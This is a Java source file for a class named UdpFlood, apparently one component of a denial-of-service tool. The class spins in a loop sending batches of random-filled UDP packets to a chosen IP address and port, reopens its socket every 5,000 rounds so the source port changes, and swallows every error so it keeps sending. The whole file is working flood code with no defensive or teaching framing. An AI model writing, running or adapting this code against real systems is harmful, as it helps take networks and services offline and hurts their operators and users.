import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.InetAddress;

class UdpFlood implements Runnable {
    private final String ip;
    private final int port;
    private final int packetSize;
    private final int batchSize;
    private final byte[] data;
    private final FastRandom random = new FastRandom();

    public UdpFlood(String ip, int port, int packetSize, int batchSize) {
        this.ip = ip;
        this.port = port;
        this.packetSize = packetSize;
        this.batchSize = batchSize;
        this.data = new byte[packetSize];
        random.nextBytes(this.data);
    }

    @Override
    public void run() {
        while (!Thread.currentThread().isInterrupted()) {
            // Re-creating the socket periodically randomizes the source port (mimicking RAW socket behavior)
            try (DatagramSocket socket = new DatagramSocket()) {
                socket.setSendBufferSize(1024 * 1024);
                InetAddress address = InetAddress.getByName(this.ip);
                DatagramPacket packet = new DatagramPacket(this.data, this.data.length, address, this.port);

                // Send 5000 packets per socket instance before switching source port
                for (int i = 0; i < 5000 && !Thread.currentThread().isInterrupted(); i++) {
                    for (int j = 0; j < this.batchSize; j++) {
                        socket.send(packet);
                    }
                }
            } catch (Exception e) {
                // Ignore and retry
            }
        }
    }
}
